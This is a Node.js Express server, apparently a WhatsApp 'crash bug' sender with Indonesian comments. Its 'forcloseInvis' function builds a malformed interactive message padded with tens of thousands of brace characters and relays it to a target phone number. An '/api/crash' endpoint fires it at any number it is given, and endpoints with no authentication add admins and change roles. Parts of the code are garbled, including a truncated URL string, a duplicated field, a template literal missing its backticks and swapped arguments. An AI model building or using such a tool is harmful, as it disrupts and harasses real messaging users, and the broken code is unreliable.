const express = require("express");
const fs = require("fs");
const crypto = require("crypto");
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static("public"));

const loadUsers = () => JSON.parse(fs.readFileSync("./users.json", "utf8"));
const saveUsers = (data) => fs.writeFileSync("./users.json", JSON.stringify(data, null, 2));

app.post("/api/add-user", (req, res) => {
  const { phone, role } = req.body;
  const users = loadUsers();
  users.push({ phone, role });
  saveUsers(users);
  res.json({ success: true, message: "User added." });
});

app.post("/api/add-admin", (req, res) => {
  const { phone } = req.body;
  const users = loadUsers();
  users.push({ phone, role: "admin" });
  saveUsers(users);
  res.json({ success: true, message: "Admin added." });
});

app.post("/api/change-role", (req, res) => {
  const { phone, newRole } = req.body;
  const users = loadUsers();
  const user = users.find(u => u.phone === phone);
  if (user) {
    user.role = newRole;
    saveUsers(users);
    res.json({ success: true, message: "Role updated." });
  } else {
    res.status(404).json({ success: false, message: "User not found." });
  }
});

// TARO FUNCTIONMY
async function forcloseInvis(sock, target) {
  const msg = await generateWaMessageFromContent(target, {
    message: {
      interactiveMessage: {
        header: {
          documentMessage: {
            url: "https:                           
            mimetype: "//example.com/dokumen.pdf",
            mimetype: "application/pdf",
            fileSha256: "sha256-hash",
            fileLength: "1024",
            pageCount: 1,
            mediaKey: "media-key",
            fileName: "Dokumen.pdf",
            fileEncSha256: "file-enc-sha256",
            directPath: "/path/to/document",
            mediaKeyTimestamp: Date.now(),
          },
          hasMediaAttachment: true,
        },
        body: {
          text: "Pesan tersembunyi" + "{".repeat(7000),
        },
        nativeFlowMessage: {
          messageParamsJson: "{".repeat(90000),
        },
        contextInfo: {
          mentionedJid: [target],
          groupMentions: [
            {
              groupJid: target,
              groupSubject: "Grup Tersembunyi",
              groupMetadata: {
                creationTimestamp: Date.now(),
                ownerJid: "owner-jid",
                adminJids: ["admin-jid"],
              },
            },
          ],
          externalContextInfo: {
            customTag: "Tersembunyi",
            securityLevel: 0,
            referenceCode: "ref-code",
            timestamp: Date.now(),
            messageId: MSG_${Math.random().toString(36).slice(2)},
            userId: "user-id",
          },
          isForwarded: true,
          quotedMessage: {
            documentMessage: {
              url: "https://example.com/dokumen.pdf",
              mimetype: "application/pdf",
              fileSha256: "sha256-hash",
              fileLength: "1024",
              pageCount: 1,
              mediaKey: "media-key",
              fileName: "Dokumen.pdf",
              fileEncSha256: "file-enc-sha256",
              directPath: "/path/to/document",
              mediaKeyTimestamp: Date.now(),
            },
          },
        },
      },
    },
  }, {});

  await sock.relayMessage(target, msg.message, {
    participant: { jid: target },
    messageId: msg.key.id,
  });
}

//BATES FUNCTION 

app.post("/api/crash", async (req, res) => {
  const { target } = req.body;
  if (!target) {
    return res.status(400).json({ success: false, message: "Target number is required." });
  }

  try {
    await forcloseInvis(target, {}); // Dummy sock untuk testing lokal //InvisibleHome ubah ke nama asyn functionnya
    res.json({ success: true, message: `Bug terkirim ke ${target}` });
  } catch (err) {
    res.status(500).json({ success: false, message: "Gagal kirim bug", error: err.message });
  }
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
